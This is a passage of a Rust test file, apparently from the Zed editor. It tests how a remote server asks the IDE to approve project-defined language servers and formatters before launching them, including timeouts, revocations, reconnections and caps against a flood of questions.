    let fs = remote_tree(settings.to_string(), server_cx).await;
    let (client, headless) = session_without_launch_approvals(&fs, cx, server_cx).await;
    let languages = host_languages(&headless, server_cx);
    let mut fake_servers = register_fake_server_on_host(&languages, PROJECT_SERVER);
    let (mut binary_statuses, _binary_status_subscription) =
        languages.language_server_binary_statuses();
    let session = client.read_with(cx, |client, _| client.proto_client());
    let buffer_id = open_buffer_over_session(&session, cx).await;

    session
        .request(proto::RegisterBufferWithLanguageServers {
            project_id: proto::REMOTE_SERVER_PROJECT_ID,
            buffer_id,
            only_servers: Vec::new(),
        })
        .await
        .unwrap();
    cx.run_until_parked();
    assert!(fake_servers.try_recv().is_err());
    let failure = last_failure(&mut binary_statuses, PROJECT_SERVER)
        .expect("the remote host reports why the server did not start");
    assert!(
        failure.contains("The launch approval cannot be checked"),
        "{failure}"
    );

    let format = session.request(format_request(buffer_id)).await;
    assert!(
        format.is_ok(),
        "the formatter is skipped rather than run: {format:?}"
    );
}

// An IDE from before ADR-F50 cannot read the question and never answers: the
// save goes on after a short wait, the user hears why, and later launches
// are refused at once instead of each waiting again, until a new connection.
#[gpui::test]
async fn test_an_ide_that_does_not_answer_gets_nothing_formatted(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = remote_tree(formatter_settings().to_string(), server_cx).await;
    let (client, headless) = session_without_launch_approvals(&fs, cx, server_cx).await;
    let session = client.read_with(cx, |client, _| client.proto_client());
    let questions = Arc::new(AtomicUsize::new(0));
    session.add_request_handler(client.downgrade(), {
        let questions = questions.clone();
        move |_, _: TypedEnvelope<proto::RequestProjectLaunchApproval>, _| {
            questions.fetch_add(1, Ordering::SeqCst);
            futures::future::pending::<anyhow::Result<proto::RequestProjectLaunchApprovalResponse>>(
            )
        }
    });
    let notifications = Rc::new(RefCell::new(Vec::new()));
    let _subscription = server_cx.update(|cx| {
        let lsp_store = headless.read(cx).lsp_store.clone();
        let notifications = notifications.clone();
        cx.subscribe(&lsp_store, move |_, event, _| {
            if let LspStoreEvent::Notification(message) = event {
                notifications.borrow_mut().push(message.clone());
            }
        })
    });
    let buffer_id = open_buffer_over_session(&session, cx).await;

    let formatted = Arc::new(AtomicBool::new(false));
    let format = cx.executor().spawn({
        let formatted = formatted.clone();
        let request = session.request(format_request(buffer_id));
        async move {
            let result = request.await;
            formatted.store(true, Ordering::SeqCst);
            result
        }
    });
    cx.run_until_parked();
    assert_eq!(questions.load(Ordering::SeqCst), 1, "the IDE was asked");
    assert!(
        !formatted.load(Ordering::SeqCst),
        "the save waits for the answer until the timeout"
    );
    cx.executor().advance_clock(Duration::from_secs(6));
    cx.run_until_parked();
    assert!(
        formatted.load(Ordering::SeqCst),
        "a save waits 5 seconds at most"
    );
    let format = format.await;
    assert!(
        format.is_ok(),
        "the formatter is skipped rather than run: {format:?}"
    );
    assert!(
        notifications
            .borrow()
            .iter()
            .any(|message| message.contains("was not run")),
        "the user hears why: {:?}",
        notifications.borrow()
    );

    let format = session.request(format_request(buffer_id));
    cx.run_until_parked();
    assert!(format.await.is_ok());
    assert_eq!(
        questions.load(Ordering::SeqCst),
        1,
        "later saves are not held up again"
    );

    // A new connection may bring an IDE that answers.
    headless.update(server_cx, |headless, cx| headless.connection_restored(cx));
    let format = cx
        .executor()
        .spawn(session.request(format_request(buffer_id)));
    cx.run_until_parked();
    assert_eq!(
        questions.load(Ordering::SeqCst),
        2,
        "asked again on the new connection"
    );
    cx.executor().advance_clock(Duration::from_secs(6));
    cx.run_until_parked();
    assert!(format.await.is_ok());
}

// A decision the IDE pushes while its answer is on the way wins over that
// answer: a revocation makes the remote server ask again, a few times at
// most, and a denial stands.
#[gpui::test]
async fn test_a_decision_pushed_ahead_of_an_answer_wins(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = remote_tree(formatter_settings().to_string(), server_cx).await;
    let (client, _headless) = session_without_launch_approvals(&fs, cx, server_cx).await;
    let session = client.read_with(cx, |client, _| client.proto_client());
    let questions = Arc::new(AtomicUsize::new(0));
    session.add_request_handler(client.downgrade(), {
        let questions = questions.clone();
        let session = session.clone();
        move |_, envelope: TypedEnvelope<proto::RequestProjectLaunchApproval>, _| {
            let question = questions.fetch_add(1, Ordering::SeqCst) + 1;
            let session = session.clone();
            let remote_key = envelope.payload.remote_key;
            async move {
                // The push is acknowledged before the answer goes out, so the
                // remote server has taken it in by the time the answer comes.
                if question <= 3 {
                    session
                        .request(proto::ProjectLaunchApprovalRevoked {
                            project_id: proto::REMOTE_SERVER_PROJECT_ID,
                            remote_key,
                        })
                        .await?;
                } else {
                    session
                        .request(proto::ProjectLaunchApprovalDecided {
                            project_id: proto::REMOTE_SERVER_PROJECT_ID,
                            remote_key,
                            approved: false,
                        })
                        .await?;
                }
                anyhow::Ok(proto::RequestProjectLaunchApprovalResponse {
                    state: proto::ProjectLaunchApprovalState::LaunchApprovalApproved as i32,
                    reason: None,
                })
            }
        }
    });
    let buffer_id = open_buffer_over_session(&session, cx).await;

    let format = session.request(format_request(buffer_id));
    cx.run_until_parked();
    assert!(
        format.await.is_ok(),
        "the approval never stands, so the formatter does not run"
    );
    assert_eq!(
        questions.load(Ordering::SeqCst),
        3,
        "asked again after each revocation, three times in all"
    );

    let format = session.request(format_request(buffer_id));
    cx.run_until_parked();
    assert!(
        format.await.is_ok(),
        "the denial pushed ahead of the approval wins"
    );
    assert_eq!(questions.load(Ordering::SeqCst), 4);

    let format = session.request(format_request(buffer_id));
    cx.run_until_parked();
    assert!(format.await.is_ok());
    assert_eq!(
        questions.load(Ordering::SeqCst),
        4,
        "the denial is kept for the session"
    );
}

// A remote server that stops waiting takes its question back, and the IDE's
// notification about it goes away.
#[gpui::test]
async fn test_a_launch_the_remote_server_stops_waiting_for_is_withdrawn(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let (_fs, project, headless) =
        remote_project_with_language_server(json!({ "path": "project-lsp-binary" }), cx, server_cx)
            .await;
    let _fake_servers =
        register_fake_server_on_host(&host_languages(&headless, server_cx), PROJECT_SERVER);
    let (_buffer, _handle) =
        open_with_language_servers(&project, path!("/code/project1"), cx).await;
    let pending = pending_launches(cx);
    assert_eq!(pending.len(), 1, "{pending:?}");
    let approvals = cx.update(ProjectLaunchApprovals::global);
    let events = Rc::new(RefCell::new(Vec::new()));
    let _subscription = cx.update(|cx| {
        let events = events.clone();
        cx.subscribe(&approvals, move |_, event, _| {
            events.borrow_mut().push(event.clone())
        })
    });

    project.update(cx, |project, cx| {
        project
            .lsp_store()
            .update(cx, |lsp_store, cx| lsp_store.stop_all_language_servers(cx))
    });
    cx.run_until_parked();
    // A server that is still starting gets a few seconds before it is dropped.
    cx.executor().advance_clock(Duration::from_secs(6));
    cx.run_until_parked();
    // The IDE takes the launch away a few seconds later, unless it is asked
    // about again.
    cx.executor().advance_clock(Duration::from_secs(6));
    cx.run_until_parked();
    assert!(pending_launches(cx).is_empty());
    assert!(
        events.borrow().iter().any(|event| matches!(
            event,
            ProjectLaunchApprovalsEvent::PendingLaunchWithdrawn(key) if *key == pending[0].key
        )),
        "the notification is dismissed: {:?}",
        events.borrow()
    );
}

// A restart withdraws a launch and asks about it again at once: the IDE keeps
// it in front of the user as it was, instead of taking it away and bringing it
// up again, and approving it works.
#[gpui::test]
async fn test_a_launch_asked_about_again_at_once_stays_in_front_of_the_user(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    cx.update(|cx| cx.set_global(db::AppDatabase::test_new()));
    let (_project, worktree_id, session) = questioned_project(cx, server_cx).await;
    let approvals = cx.update(ProjectLaunchApprovals::global);
    let events = Rc::new(RefCell::new(Vec::new()));
    let _subscription = cx.update(|cx| {
        let events = events.clone();
        cx.subscribe(&approvals, move |_, event, _| {
            events.borrow_mut().push(event.clone())
        })
    });
    let appeared = {
        let events = events.clone();
        move || {
            events
                .borrow()
                .iter()
                .filter(|event| {
                    matches!(event, ProjectLaunchApprovalsEvent::PendingLaunchAppeared(_))
                })
                .count()
        }
    };
    let pending = proto::ProjectLaunchApprovalState::LaunchApprovalPending as i32;

    for _ in 0..10 {
        let answer = ask_the_ide(&session, formatter_question(worktree_id, 0), cx).await;
        assert_eq!(answer.state, pending, "{answer:?}");
        withdraw_from_the_ide(&session, 0, cx).await;
        cx.executor().advance_clock(Duration::from_secs(1));
        cx.run_until_parked();
    }
    let answer = ask_the_ide(&session, formatter_question(worktree_id, 0), cx).await;
    assert_eq!(answer.state, pending, "{answer:?}");
    cx.executor().advance_clock(Duration::from_secs(10));
    cx.run_until_parked();
    assert_eq!(pending_launches(cx).len(), 1);
    assert_eq!(appeared(), 1, "brought up once: {:?}", events.borrow());
    assert!(
        !events.borrow().iter().any(|event| matches!(
            event,
            ProjectLaunchApprovalsEvent::PendingLaunchWithdrawn(_)
        )),
        "never taken away: {:?}",
        events.borrow()
    );

    // Taken away once it stays withdrawn, it is not brought up again when it
    // is asked about.
    withdraw_from_the_ide(&session, 0, cx).await;
    cx.executor().advance_clock(Duration::from_secs(6));
    cx.run_until_parked();
    assert!(pending_launches(cx).is_empty());
    let answer = ask_the_ide(&session, formatter_question(worktree_id, 0), cx).await;
    assert_eq!(answer.state, pending, "{answer:?}");
    assert_eq!(appeared(), 1, "{:?}", events.borrow());

    let shown = pending_launches(cx);
    assert_eq!(shown.len(), 1, "{shown:?}");
    approvals
        .update(cx, |approvals, cx| {
            approvals.approve_pending(&shown[0].key, cx)
        })
        .await
        .expect("the approval is stored");
    cx.run_until_parked();
    let answer = ask_the_ide(&session, formatter_question(worktree_id, 0), cx).await;
    assert_eq!(
        answer.state,
        proto::ProjectLaunchApprovalState::LaunchApprovalApproved as i32,
        "{answer:?}"
    );
}

// After a reconnection the IDE repeats what it decided, so that a revocation
// lost with the old connection still reaches the remote server.
#[gpui::test]
async fn test_a_reconnection_repeats_the_decisions(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let (_fs, project, headless) =
        remote_project_with_language_server(json!({ "path": "project-lsp-binary" }), cx, server_cx)
            .await;
    let mut fake_servers =
        register_fake_server_on_host(&host_languages(&headless, server_cx), PROJECT_SERVER);
    let (_buffer, _handle) =
        open_with_language_servers(&project, path!("/code/project1"), cx).await;
    let key = pending_launches(cx)
        .first()
        .map(|launch| launch.key.clone())
        .expect("the binary waits for approval");
    let approvals = cx.update(ProjectLaunchApprovals::global);
    approvals
        .update(cx, |approvals, cx| approvals.approve_pending(&key, cx))
        .await
        .expect("the approval is stored");
    cx.run_until_parked();
    fake_servers
        .next()
        .await
        .expect("the approved server starts");
    cx.run_until_parked();
    approvals
        .update(cx, |approvals, cx| approvals.revoke(&key, cx))
        .await
        .expect("the approval is revoked");
    cx.run_until_parked();
    assert!(!runs_language_server(&headless, PROJECT_SERVER, server_cx));

    let pushes = Rc::new(RefCell::new(Vec::new()));
    let _subscription = server_cx.update(|cx| {
        let launch_approvals = headless.read(cx).launch_approvals.clone();
        let pushes = pushes.clone();
        cx.subscribe(&launch_approvals, move |_, event, _| {
            pushes.borrow_mut().push(event.clone())
        })
    });
    let remote_client = project
        .read_with(cx, |project, _| project.remote_client())
        .expect("a remote project");
    remote_client
        .update(cx, |remote_client, cx| {
            remote_client.simulate_disconnect(cx)
        })
        .detach();
    cx.run_until_parked();
    assert!(
        remote_client.read_with(cx, |remote_client, _| remote_client.connection_state())
            == remote::ConnectionState::Connected,
        "the IDE reconnected"
    );
    // The revocation that went out before was acknowledged, so this one is
    // the repetition.
    assert!(
        pushes
            .borrow()
            .iter()
            .any(|event| matches!(event, ProjectLaunchApprovalsEvent::LaunchApprovalRevoked(_))),
        "the revocation is repeated on the new connection: {:?}",
        pushes.borrow()
    );
}

// Taking an approval back while the IDE knows it is disconnected tells the
// user that the remote server hears of it only on reconnecting.
#[gpui::test]
async fn test_revoking_while_disconnected_says_when_it_takes_effect(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let (_fs, project, headless) =
        remote_project_with_language_server(json!({ "path": "project-lsp-binary" }), cx, server_cx)
            .await;
    let mut fake_servers =
        register_fake_server_on_host(&host_languages(&headless, server_cx), PROJECT_SERVER);
    let (_buffer, _handle) =
        open_with_language_servers(&project, path!("/code/project1"), cx).await;
    let key = pending_launches(cx)
        .first()
        .map(|launch| launch.key.clone())
        .expect("the binary waits for approval");
    let approvals = cx.update(ProjectLaunchApprovals::global);
    approvals
        .update(cx, |approvals, cx| approvals.approve_pending(&key, cx))
        .await
        .expect("the approval is stored");
    cx.run_until_parked();
    fake_servers
        .next()
        .await
        .expect("the approved server starts");
    cx.run_until_parked();

    let toasts = Rc::new(RefCell::new(Vec::new()));
    let _subscription = cx.update(|cx| {
        let toasts = toasts.clone();
        cx.subscribe(&project, move |_, event, _| {
            if let project::Event::Toast { message, .. } = event {
                toasts.borrow_mut().push(message.clone());
            }
        })
    });
    let remote_client = project
        .read_with(cx, |project, _| project.remote_client())
        .expect("a remote project");
    remote_client.update(cx, |remote_client, cx| {
        remote_client.force_server_not_running(cx)
    });
    approvals
        .update(cx, |approvals, cx| approvals.revoke(&key, cx))
        .await
        .expect("the approval is revoked");
    cx.run_until_parked();
    assert!(
        toasts
            .borrow()
            .iter()
            .any(|message| message.contains("the revocation reaches it when it reconnects")),
        "{:?}",
        toasts.borrow()
    );
}

async fn ask_the_ide(
    session: &rpc::AnyProtoClient,
    question: proto::RequestProjectLaunchApproval,
    cx: &mut TestAppContext,
) -> proto::RequestProjectLaunchApprovalResponse {
    let answer = session.request(question);
    cx.run_until_parked();
    answer.await.unwrap()
}

fn formatter_question(worktree_id: u64, index: u64) -> proto::RequestProjectLaunchApproval {
    launch_question(
        worktree_id,
        index,
        proto::ProjectLaunchKind::LaunchKindExternalFormatter,
        &format!("fmt-{index}"),
    )
}

fn launch_question(
    worktree_id: u64,
    index: u64,
    kind: proto::ProjectLaunchKind,
    name: &str,
) -> proto::RequestProjectLaunchApproval {
    proto::RequestProjectLaunchApproval {
        project_id: proto::REMOTE_SERVER_PROJECT_ID,
        remote_key: format!("{index:064x}"),
        kind: kind as i32,
        name: name.to_string(),
        program: name.to_string(),
        definition_file: Some(
            proto::request_project_launch_approval::DefinitionFile::WorktreeSettingsFile(
                path!("/code/project1/.zed/settings.json").to_string(),
            ),
        ),
        worktree_id,
        worktree_abs_path: path!("/code/project1").to_string(),
        working_directory: Some(path!("/code/project1").to_string()),
        ..Default::default()
    }
}

/// A remote project, with the session its server puts questions to the IDE
/// over, to ask them the way a misbehaving remote server would.
async fn questioned_project(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) -> (Entity<Project>, u64, rpc::AnyProtoClient) {
    let fs = remote_tree("{}".to_string(), server_cx).await;
    let (project, headless) = init_test(&fs, cx, server_cx).await;
    let worktree_id = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap()
        .0
        .read_with(cx, |worktree, _| worktree.id().to_proto());
    cx.run_until_parked();
    let session = server_cx.read(|cx| headless.read(cx).session.clone());
    (project, worktree_id, session)
}

fn notified_key_count(cx: &mut TestAppContext) -> usize {
    cx.update(|cx| {
        ProjectLaunchApprovals::global(cx)
            .read(cx)
            .notified_key_count()
    })
}

async fn withdraw_from_the_ide(session: &rpc::AnyProtoClient, index: u64, cx: &mut TestAppContext) {
    let withdrawn = session.request(proto::WithdrawProjectLaunchApproval {
        project_id: proto::REMOTE_SERVER_PROJECT_ID,
        remote_key: format!("{index:064x}"),
    });
    cx.run_until_parked();
    withdrawn.await.unwrap();
}

// A remote server cannot flood the IDE with questions: only so many launches
// of one project wait at once, one it stopped waiting for keeps its room for
// a while unless it is asked about again, and only language servers the IDE
// knows are asked about.
#[gpui::test]
async fn test_a_remote_server_cannot_flood_the_ide_with_questions(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    cx.update(|cx| cx.set_global(db::AppDatabase::test_new()));
    let (_project, worktree_id, session) = questioned_project(cx, server_cx).await;
    let pending = proto::ProjectLaunchApprovalState::LaunchApprovalPending as i32;
    let unavailable = proto::ProjectLaunchApprovalState::LaunchApprovalUnavailable as i32;
    let refused_as_too_many = |answer: &proto::RequestProjectLaunchApprovalResponse| {
        answer.state == proto::ProjectLaunchApprovalState::LaunchApprovalDeferred as i32
            && answer
                .reason
                .as_deref()
                .is_some_and(|reason| reason.contains("Too many"))
    };

    for index in 0..32 {
        let answer = ask_the_ide(&session, formatter_question(worktree_id, index), cx).await;
        assert_eq!(answer.state, pending, "{answer:?}");
    }
    let answer = ask_the_ide(&session, formatter_question(worktree_id, 32), cx).await;
    assert!(refused_as_too_many(&answer), "{answer:?}");
    assert_eq!(
        pending_launches(cx).len(),
        32,
        "no notification beyond the cap"
    );

    let answer = ask_the_ide(
        &session,
        launch_question(
            worktree_id,
            33,
            proto::ProjectLaunchKind::LaunchKindLanguageServerBinary,
            "unknown_lsp",
        ),
        cx,
    )
    .await;
    assert_eq!(answer.state, unavailable, "{answer:?}");
    assert!(
        answer
            .reason
            .as_deref()
            .is_some_and(|reason| reason.contains("which this IDE does not know")),
        "{answer:?}"
    );

    for index in 0..32 {
        withdraw_from_the_ide(&session, index, cx).await;
    }
    cx.executor().advance_clock(Duration::from_secs(6));
    cx.run_until_parked();
    assert!(pending_launches(cx).is_empty());
    assert_eq!(
        notified_key_count(cx),
        32,
        "remembered for the cooldown, so that asking again brings nothing up again"
    );

    // Asking about ever new launches and withdrawing them raises no more
    // notifications than waiting would.
    for index in 40..80 {
        let answer = ask_the_ide(&session, formatter_question(worktree_id, index), cx).await;
        assert!(
            refused_as_too_many(&answer),
            "withdrawn launches still count for a while: {answer:?}"
        );
        withdraw_from_the_ide(&session, index, cx).await;
    }
    assert!(pending_launches(cx).is_empty());

    // A launch asked about again, however often its definition changed in
    // between, was only restarted: it keeps the room it had.
    for index in 100..140 {
        let answer = ask_the_ide(
            &session,
            launch_question(
                worktree_id,
                index,
                proto::ProjectLaunchKind::LaunchKindExternalFormatter,
                "fmt-5",
            ),
            cx,
        )
        .await;
        assert_eq!(answer.state, pending, "{answer:?}");
        withdraw_from_the_ide(&session, index, cx).await;
    }
    let answer = ask_the_ide(&session, formatter_question(worktree_id, 80), cx).await;
    assert!(refused_as_too_many(&answer), "{answer:?}");

    cx.executor().advance_clock(Duration::from_secs(6));
    cx.run_until_parked();
    cx.executor().advance_clock(Duration::from_secs(11 * 60));
    let answer = ask_the_ide(&session, formatter_question(worktree_id, 81), cx).await;
    assert_eq!(answer.state, pending, "{answer:?}");
    assert_eq!(
        notified_key_count(cx),
        1,
        "the others are forgotten with their cooldown"
    );
}

// Approved launches are never forgotten, so that a later revocation still
// reaches the remote server: with nothing else to make room, a new question
// is refused instead.
#[gpui::test]
async fn test_approved_launches_are_never_forgotten(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    cx.update(ProjectLaunchApprovals::approve_everything_for_tests);
    let (_project, worktree_id, session) = questioned_project(cx, server_cx).await;
    let approved = proto::ProjectLaunchApprovalState::LaunchApprovalApproved as i32;

    for index in 0..256 {
        let answer = ask_the_ide(&session, formatter_question(worktree_id, index), cx).await;
        assert_eq!(answer.state, approved, "{answer:?}");
    }
    let answer = ask_the_ide(&session, formatter_question(worktree_id, 256), cx).await;
    assert_eq!(
        answer.state,
        proto::ProjectLaunchApprovalState::LaunchApprovalUnavailable as i32,
        "{answer:?}"
    );
    assert!(
        answer
            .reason
            .as_deref()
            .is_some_and(|reason| reason.contains("Too many approved launches")),
        "{answer:?}"
    );
    let answer = ask_the_ide(&session, formatter_question(worktree_id, 0), cx).await;
    assert_eq!(
        answer.state, approved,
        "a launch it knows is still answered: {answer:?}"
    );
}

// A save that gave up on a stalled IDE does not stop language servers from
// asking: one that starts meanwhile waits for the IDE, says why once its own
// wait runs out, stops saying so when the IDE answers, and starts once
// approved, with no restart.
#[gpui::test]
async fn test_a_stalled_ide_holds_language_servers_until_it_answers(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let mut settings = formatter_settings();
    settings["languages"] = json!({ "Rust": { "language_servers": [PROJECT_SERVER] } });
    settings["lsp"] = json!({ "project_lsp": { "binary": { "path": "project-lsp-binary" } } });
    let fs = remote_tree(settings.to_string(), server_cx).await;
    let (client, headless) = session_without_launch_approvals(&fs, cx, server_cx).await;
    let languages = host_languages(&headless, server_cx);
    let mut fake_servers = register_fake_server_on_host(&languages, PROJECT_SERVER);
    let (mut binary_statuses, _binary_status_subscription) =
        languages.language_server_binary_statuses();
    let session = client.read_with(cx, |client, _| client.proto_client());
    let (end_stall, stall_ended) = futures::channel::oneshot::channel::<()>();
    let stall_ended = futures::FutureExt::shared(stall_ended);
    let questions = Arc::new(AtomicUsize::new(0));
    let language_server_keys = Arc::new(std::sync::Mutex::new(Vec::new()));
    session.add_request_handler(client.downgrade(), {
        let questions = questions.clone();
        let language_server_keys = language_server_keys.clone();
        move |_, envelope: TypedEnvelope<proto::RequestProjectLaunchApproval>, _| {
            questions.fetch_add(1, Ordering::SeqCst);
            if envelope.payload.kind
                == proto::ProjectLaunchKind::LaunchKindLanguageServerBinary as i32
            {
                language_server_keys
                    .lock()
                    .unwrap()
                    .push(envelope.payload.remote_key);
            }
            let stall_ended = stall_ended.clone();
            async move {
                stall_ended.await?;
                anyhow::Ok(proto::RequestProjectLaunchApprovalResponse {
                    state: proto::ProjectLaunchApprovalState::LaunchApprovalPending as i32,
                    reason: None,
                })
            }
        }
    });
    let buffer_id = open_buffer_over_session(&session, cx).await;

    let format = cx
        .executor()
        .spawn(session.request(format_request(buffer_id)));
    cx.run_until_parked();
    cx.executor().advance_clock(Duration::from_secs(6));
    cx.run_until_parked();
    assert!(format.await.is_ok(), "the save gave up on the IDE");

    let registered = session.request(proto::RegisterBufferWithLanguageServers {
        project_id: proto::REMOTE_SERVER_PROJECT_ID,
        buffer_id,
        only_servers: Vec::new(),
    });
    cx.run_until_parked();
    registered.await.unwrap();
    // The server starts a few steps after the registration is acknowledged.
    cx.run_until_parked();
    assert_eq!(
        questions.load(Ordering::SeqCst),
        2,
        "the language server still asks the IDE"
    );

    cx.executor().advance_clock(Duration::from_secs(31));
    cx.run_until_parked();
    let failure =
        last_failure(&mut binary_statuses, PROJECT_SERVER).expect("the server says why it waits");
    assert!(
        failure.contains("It starts once the IDE responds"),
        "{failure}"
    );
    assert!(fake_servers.try_recv().is_err());

    end_stall.send(()).unwrap();
    cx.run_until_parked();
    assert!(
        fake_servers.try_recv().is_err(),
        "the IDE answered that the launch waits for the user"
    );
    assert_eq!(
        last_status(&mut binary_statuses, PROJECT_SERVER),
        Some(BinaryStatus::None),
        "the status no longer says that the server waits for the IDE"
    );

    let remote_key = language_server_keys
        .lock()
        .unwrap()
        .last()
        .cloned()
        .expect("the language server asked");
    session
        .request(proto::ProjectLaunchApprovalDecided {
            project_id: proto::REMOTE_SERVER_PROJECT_ID,
            remote_key,
            approved: true,
        })
        .await
        .unwrap();
    cx.run_until_parked();
    fake_servers
        .next()
        .await
        .expect("the language server starts once the user approves it");
}

// Rewriting a server's definition over and over, with a restart each time,
// keeps one launch waiting at the IDE: the latest definition can still be
// approved, and starts.
#[gpui::test]
async fn test_a_definition_rewritten_over_and_over_can_still_be_approved(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let (fs, project, headless) = remote_project_with_language_server(
        json!({ "path": "project-lsp-binary-0" }),
        cx,
        server_cx,
    )
    .await;
    let mut fake_servers =
        register_fake_server_on_host(&host_languages(&headless, server_cx), PROJECT_SERVER);
    let (buffer, _handle) = open_with_language_servers(&project, path!("/code/project1"), cx).await;
    assert_eq!(pending_launches(cx).len(), 1);

    for cycle in 1..=40 {
        fs.insert_file(
            path!("/code/project1/.zed/settings.json"),
            project_server_settings(json!({ "path": format!("project-lsp-binary-{cycle}") }))
                .into_bytes(),
        )
        .await;
        cx.run_until_parked();
        project.update(cx, |project, cx| {
            project.restart_language_servers_for_buffers(
                vec![buffer.clone()],
                HashSet::default(),
                cx,
            )
        });
        cx.run_until_parked();
        // A server that is still starting gets a few seconds before it is
        // dropped.
        cx.executor().advance_clock(Duration::from_secs(6));
        cx.run_until_parked();
    }
    assert!(fake_servers.try_recv().is_err());

    let pending = pending_launches(cx);
    assert_eq!(pending.len(), 1, "{pending:?}");
    assert_eq!(
        pending[0].target.display().to_string(),
        "project-lsp-binary-40"
    );
    let approvals = cx.update(ProjectLaunchApprovals::global);
    approvals
        .update(cx, |approvals, cx| {
            approvals.approve_pending(&pending[0].key, cx)
        })
        .await
        .expect("the approval is stored");
    cx.run_until_parked();
    fake_servers
        .next()
        .await
        .expect("the latest definition starts once approved");
    cx.run_until_parked();
    assert!(runs_language_server(&headless, PROJECT_SERVER, server_cx));
}

// A language server the IDE has no room for waits for room instead of
// giving up, says why meanwhile, and is asked about once the IDE decides
// something.
#[gpui::test]
async fn test_a_language_server_waits_for_room_at_the_ide(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let (_fs, project, headless) =
        remote_project_with_language_server(json!({ "path": "project-lsp-binary" }), cx, server_cx)
            .await;
    let languages = host_languages(&headless, server_cx);
    let mut fake_servers = register_fake_server_on_host(&languages, PROJECT_SERVER);
    let (mut binary_statuses, _binary_status_subscription) =
        languages.language_server_binary_statuses();
    let worktree_id = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap()
        .0
        .read_with(cx, |worktree, _| worktree.id().to_proto());
    cx.run_until_parked();
    let session = server_cx.read(|cx| headless.read(cx).session.clone());
    for index in 0..32 {
        let answer = ask_the_ide(&session, formatter_question(worktree_id, index), cx).await;
        assert_eq!(
            answer.state,
            proto::ProjectLaunchApprovalState::LaunchApprovalPending as i32,
            "{answer:?}"
        );
    }

    let (_buffer, _handle) =
        open_with_language_servers(&project, path!("/code/project1"), cx).await;
    let failure =
        last_failure(&mut binary_statuses, PROJECT_SERVER).expect("the server says why it waits");
    assert!(
        failure.contains("It is asked for once fewer are waiting"),
        "{failure}"
    );
    assert_eq!(pending_launches(cx).len(), 32);
    cx.executor().advance_clock(Duration::from_secs(61));
    cx.run_until_parked();
    assert_eq!(pending_launches(cx).len(), 32, "still no room");

    let formatter = pending_launches(cx)
        .into_iter()
        .find(|launch| launch.kind == LaunchKind::ExternalFormatter)
        .expect("a formatter waits");
    let approvals = cx.update(ProjectLaunchApprovals::global);
    approvals
        .update(cx, |approvals, cx| {
            approvals.deny_pending(&formatter.key, cx)
        })
        .await
        .expect("the denial is stored");
    cx.run_until_parked();
    let server = pending_launches(cx)
        .into_iter()
        .find(|launch| launch.kind == LaunchKind::LanguageServerBinary)
        .expect("the language server is asked about once there is room");
    assert_eq!(
        last_status(&mut binary_statuses, PROJECT_SERVER),
        Some(BinaryStatus::None),
        "the status no longer says that the server waits for room"
    );
    approvals
        .update(cx, |approvals, cx| {
            approvals.approve_pending(&server.key, cx)
        })
        .await
        .expect("the approval is stored");
    cx.run_until_parked();
    fake_servers
        .next()
        .await
        .expect("the language server starts once approved");
}

// While a question the IDE let go unanswered is still out, a restarted
// language server waits for that answer instead of asking again, until a
// new connection comes.
#[gpui::test]
async fn test_restarts_do_not_pile_up_questions_at_a_silent_ide(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = remote_tree(
        project_server_settings(json!({ "path": "project-lsp-binary" })),
        server_cx,
    )
    .await;
    let (client, headless) = session_without_launch_approvals(&fs, cx, server_cx).await;
    let mut fake_servers =
        register_fake_server_on_host(&host_languages(&headless, server_cx), PROJECT_SERVER);
    let session = client.read_with(cx, |client, _| client.proto_client());
    let questions = Arc::new(AtomicUsize::new(0));
    session.add_request_handler(client.downgrade(), {
        let questions = questions.clone();
        move |_, _: TypedEnvelope<proto::RequestProjectLaunchApproval>, _| {
            questions.fetch_add(1, Ordering::SeqCst);
            futures::future::pending::<anyhow::Result<proto::RequestProjectLaunchApprovalResponse>>(
            )
        }
    });
    let buffer_id = open_buffer_over_session(&session, cx).await;
    let registered = session.request(proto::RegisterBufferWithLanguageServers {
        project_id: proto::REMOTE_SERVER_PROJECT_ID,
        buffer_id,
        only_servers: Vec::new(),
    });
    cx.run_until_parked();
    registered.await.unwrap();
    cx.run_until_parked();
    assert_eq!(questions.load(Ordering::SeqCst), 1);
    cx.executor().advance_clock(Duration::from_secs(31));
    cx.run_until_parked();

    for _ in 0..5 {
        let restarted = session.request(proto::RestartLanguageServers {
            project_id: proto::REMOTE_SERVER_PROJECT_ID,
            buffer_ids: vec![buffer_id],
            only_servers: Vec::new(),
            all: false,
        });
        cx.run_until_parked();
        restarted.await.unwrap();
        cx.executor().advance_clock(Duration::from_secs(31));
        cx.run_until_parked();
    }
    assert_eq!(
        questions.load(Ordering::SeqCst),
        1,
        "one question at a time is out for the launch"
    );
    assert!(fake_servers.try_recv().is_err());

    // A new connection may bring an IDE that answers.
    headless.update(server_cx, |headless, cx| headless.connection_restored(cx));
    cx.run_until_parked();
    assert_eq!(
        questions.load(Ordering::SeqCst),
        2,
        "asked again on the new connection"
    );
}

// Two projects on one host are two sessions of one process (ADR-F45); a
// decision reaches the session that asked, not the other one.
#[gpui::test]
async fn test_each_session_hears_only_its_own_decisions(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    let settings = project_server_settings(json!({ "path": "project-lsp-binary" }));
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": { ".zed": { "settings.json": settings.clone() }, "src": { "lib.rs": "fn one() {}" } },
            "project2": { ".zed": { "settings.json": settings }, "src": { "lib.rs": "fn two() {}" } },
        }),
    )
    .await;
    cx.update(|cx| {
